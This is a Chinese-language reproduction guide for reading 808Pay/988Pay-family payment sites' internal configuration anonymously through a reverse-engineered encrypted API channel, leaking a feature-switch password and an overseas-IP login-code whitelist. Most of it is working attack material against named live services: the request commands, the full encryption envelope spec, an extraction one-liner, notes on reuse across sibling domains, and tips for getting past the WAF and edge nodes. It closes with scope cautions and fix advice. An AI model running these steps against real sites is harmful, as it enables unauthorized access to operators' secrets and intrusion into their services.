# 匿名读取 808Pay/988Pay 系 /api/v1/mms/home/hint/list：功能开关口令 + 境外 IP 登录口令白名单泄露

## 1. 适用面
808Pay / 988Pay 同系 SPA（登录入口 `/login?id=<id>&redirect=/scanToThird`，Vue3 前端，页面同源 API）。
API 经 `/svc/<base64url(AES-GCM(path))>` 转发；服务器公钥 `GET /key/v3/get`；配置中心为 `mms-service` 的 `home/hint` 命名空间。
同系站点换域名即可复用；`/svc` 客户端直接用库内 **988Pay 前端加密 API 逆向（ECDH-HKDF+AES-GCM+HMAC，id=39499 的 api988.js）**，只改 `HOST`。

## 2. 前置条件
- 零账号 / 零 Cookie / 零 Token / 零验证码；只读 GET，串行间隔 ≥1s。
- 能直连目标 443；本机有 TUN/系统代理时 **必须 `--noproxy '*'`**（脚本内 `ProxyHandler({})` / `requests trust_env=False`）。
- node 18+（WebCrypto）或 python3 + cryptography，用来复刻 ECDH/HKDF/AES-GCM/HMAC 信封。

## 3. 复现步骤

```bash
# [1] 取服务器公钥（明文信任根），确认 200 + base64(JSON JWK)
node api988.js GET /key/v3/get
#   -> {"publicKey":"<ECDH P-256 JWK base64url>", ...}

# [2] 匿名调用配置接口（走 /svc 加密通道，无任何会话头）
node api988.js GET /api/v1/mms/home/hint/list
#   -> 解密后: {"code":0,"msg":"操作成功","data":[ <约 80 条 hint> ]}

# [3] 取 APP 分发配置（同命名空间，同样匿名）
node api988.js GET /api/v1/mms/home/app/android
#   -> {"code":0,"data":{"versionName":"...","downloadUrl":"...","website":"..."}}
```

信封契约（手工实现时照此拼）：

```
GET /svc/<urlsafe_b64(AES-256-GCM(key_aes, iv, plaintext=path))>
X-Key: urlsafe_b64(会话 JWK 公钥 JSON)
X-Sign: urlsafe_b64(iv)
X-Encrypt-Ver: 3
X-Encrypt-Timestamp: <毫秒时间戳>
X-Encrypt-Signature: urlsafe_b64(HMAC-SHA256(key_hmac, "<signedPart>|<ts>|<ivB64>"))
  signedPart = 明文 path（GET/DELETE）或 明文 body（POST/PUT）
响应：body = base64(AES-GCM 密文)，IV 在响应头 x-sign
```

提取（解密后按 hintCode 建索引，content 是 JSON 字符串，需二次解析）：

```bash
node -e '
const {call}=require("./api988.js");
call("GET","/api/v1/mms/home/hint/list").then(r=>{
  const d=JSON.parse(r.decoded).data;
  for(const h of d) if(["func_switch_config","home_warning_login_msg"].includes(h.hintCode))
    console.log(h.hintCode, JSON.stringify(JSON.parse(h.content)));
});'
```

## 4. 判据
1. `code:0` 且 `data` 条数约 80（全量配置，不是单键查询）。
2. 存在 `hintCode=func_switch_config`，其 `content` 内有 **功能开关口令字段 `switchPassword`（明文数字）**。
3. 存在 `hintCode=home_warning_login_msg`，其 `content` 内有 **`logincode` 数组 = 境外 IP 登录口令白名单**（短数字串 + 品牌域名，长度 3~4）。
4. `status=false` 的已关闭配置（如 TestFlight 邀请链接）同样被下发 ⇒ 服务端只存"开关态"，不据此过滤下发内容。
5. **对照实验（必做）**：同主机 `GET /api/v1/mms/front/member/sys_time` 无 token 应返回 `{"code":10004,"msg":"您未登录或登录已失效"}`。这条用来证明"不是整个网关裸奔"，而是该配置接口单独漏挂鉴权，报告口径才不会夸大。

## 5. 价值与边界（写报告务必保留）
- 泄露内容属内部运营配置：功能开关口令、境外/地区登录口令白名单、APP 分发地址与官网。
- **消费点未验活**：对 `main.js / login_chunk.js / scanToPay.js / useLogin.js / trade.js` grep `switchPassword|func_switch_config` 均 0 命中 ⇒ Web 前端不用它。禁止直接写成"鉴权绕过 / 可进后台"。合理猜测是 App 端登录或地区风控使用（例如登录请求带上该口令以放行境外 IP），需在 APK/Flutter 包或 `/api/v1/auth/*` 登录链路取证后才升级。
- 别把该口令拿去撞管理端/后台登录，那属于另一条线，且大概率无对应账户体系。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| `code:10004` | 用了受保护的 `/front` 前缀 | 改 `/api/v1/mms/home/*` |
| 500 / 签名失败 | 会话公钥过期，或 UA 被 WAF 拦 | 重新 `GET /key/v3/get` 建会话；补浏览器 UA |
| 解密结果为空 | 响应头无 `x-sign`，边缘返回了错误页 | 看 status/body 原始字节，换出口或钉源站 IP |
| 返回 HTML 首页 | 本机代理污染 | `--noproxy '*'` / 脚本内禁代理 |
| 条数明显变少 | 命中不同边缘节点或灰度环境 | `--resolve` 钉源站 IP 复测 |

## 7. 修复建议
`home/hint` 只做字段白名单投影（前端需要的键才下发）；口令、登录白名单、邀请链接等敏感配置一律留在服务端；配置接口至少加会话校验或签名+时间戳的服务端授权，而不是仅靠前端加密通道。